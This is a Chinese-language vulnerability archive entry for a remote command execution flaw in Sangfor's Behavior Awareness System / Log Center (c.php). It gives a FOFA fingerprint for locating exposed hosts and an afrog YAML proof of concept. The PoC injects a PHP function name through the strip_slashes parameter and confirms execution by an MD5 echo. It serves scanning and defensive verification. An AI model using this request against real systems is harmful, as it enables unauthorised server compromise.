---
title: 'sangfor-logcent-rce: 深信服行为感知系统/日志中心 c.php 远程命令执行'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: 深信服行为感知系统 日志中心
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-logcent-rce.yaml
biupoc_url: https://poc.biu.life/ti/E_pz5JDDMuIGVGwWlcn0LOw0zf_hpgE49YzlZXbPWXoPaNTfQNsBsIZVQoloVFmpIuiIagn60gRKyQZAYFgpssqpwY7YVih9uPqAfsc6olBWManaTQ76jK8IhcrGZJfLYucNjLlRTLdWbjlOG1CXTOE
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%B7%B1%E4%BF%A1%E6%9C%8D-%E8%A1%8C%E4%B8%BA%E6%84%9F%E7%9F%A5%E7%B3%BB%E7%BB%9F-c.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_46801402/article/details/127764994
- https://jiwo.org/ken/detail.php?id=3241
- https://www.saury.net/2106.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%B7%B1%E4%BF%A1%E6%9C%8D-%E6%97%A5%E5%BF%97%E4%B8%AD%E5%BF%83-c.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1315319.html
- https://www.ddpoc.com/poc/DVB-2021-2501.html
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/Web%E5%AE%89%E5%85%A8/%E6%B7%B1%E4%BF%A1%E6%9C%8D/%E6%B7%B1%E4%BF%A1%E6%9C%8D%E8%A1%8C%E4%B8%BA%E6%84%9F%E7%9F%A5%E7%B3%BB%E7%BB%9F%E5%92%8C%E6%97%A5%E5%BF%97%E4%B8%AD%E5%BF%83%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/%E6%B7%B1%E4%BF%A1%E6%9C%8D%E8%A1%8C%E4%B8%BA%E6%84%9F%E7%9F%A5%E7%B3%BB%E7%BB%9F%E5%92%8C%E6%97%A5%E5%BF%97%E4%B8%AD%E5%BF%83%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
---

# sangfor-logcent-rce: 深信服行为感知系统/日志中心 c.php 远程命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E_pz5JDDMuIGVGwWlcn0LOw0zf_hpgE49YzlZXbPWXoPaNTfQNsBsIZVQoloVFmpIuiIagn60gRKyQZAYFgpssqpwY7YVih9uPqAfsc6olBWManaTQ76jK8IhcrGZJfLYucNjLlRTLdWbjlOG1CXTOE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：深信服行为感知系统 日志中心
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

深信服行为感知系统BA（Behavior Awareness System），是深信服上网行为管理的又一大颠覆式创新，它基于上网行为管理的海量上网日志，对用户行为特征进行深度建模分析，不断推出不同场景的行为感知应用，持续挖掘数据价值，帮助组织洞悉行为风险，简化运维管理。深信服行为感知系统/日志中心系统存在远程命令执行漏洞，攻击者通过漏洞可以上传木马文件，导致服务器失陷。fofa：body="isHighPerformance : !!SFIsHighPerformance,"

## PoC

```yaml
id: sangfor-logcent-rce

info:
  name: 深信服行为感知系统/日志中心 c.php 远程命令执行
  author: daffainfo
  severity: critical
  verified: true
  description: |
    深信服行为感知系统BA（Behavior Awareness System），是深信服上网行为管理的又一大颠覆式创新，它基于上网行为管理的海量上网日志，对用户行为特征进行深度建模分析，不断推出不同场景的行为感知应用，持续挖掘数据价值，帮助组织洞悉行为风险，简化运维管理。深信服行为感知系统/日志中心系统存在远程命令执行漏洞，攻击者通过漏洞可以上传木马文件，导致服务器失陷。
    fofa：body="isHighPerformance : !!SFIsHighPerformance,"
  reference:
    - https://mp.weixin.qq.com/s/t5DF-O5uW1Fgnc9kkAlPiQ

set:
  randstr: randomLowercase(10)
  md5: md5(randstr)
rules:
  r0:
    request:
      method: GET
      path: /tool/log/c.php?strip_slashes=md5&host={{randstr}}
    expression: response.status == 200 && response.body.bcontains(bytes(md5)) 
expression: r0()
```

独立文件：[`pocs/2025/2025_sangfor-logcent-rce-深信服行为感知系统-日志中心-c-php-远程命令执行.yaml`](../../pocs/2025/2025_sangfor-logcent-rce-深信服行为感知系统-日志中心-c-php-远程命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-logcent-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%B7%B1%E4%BF%A1%E6%9C%8D-%E8%A1%8C%E4%B8%BA%E6%84%9F%E7%9F%A5%E7%B3%BB%E7%BB%9F-c.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_46801402/article/details/127764994
- https://jiwo.org/ken/detail.php?id=3241
- https://www.saury.net/2106.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%B7%B1%E4%BF%A1%E6%9C%8D-%E6%97%A5%E5%BF%97%E4%B8%AD%E5%BF%83-c.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1315319.html
- https://www.ddpoc.com/poc/DVB-2021-2501.html
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/Web%E5%AE%89%E5%85%A8/%E6%B7%B1%E4%BF%A1%E6%9C%8D/%E6%B7%B1%E4%BF%A1%E6%9C%8D%E8%A1%8C%E4%B8%BA%E6%84%9F%E7%9F%A5%E7%B3%BB%E7%BB%9F%E5%92%8C%E6%97%A5%E5%BF%97%E4%B8%AD%E5%BF%83%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/%E6%B7%B1%E4%BF%A1%E6%9C%8D%E8%A1%8C%E4%B8%BA%E6%84%9F%E7%9F%A5%E7%B3%BB%E7%BB%9F%E5%92%8C%E6%97%A5%E5%BF%97%E4%B8%AD%E5%BF%83%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
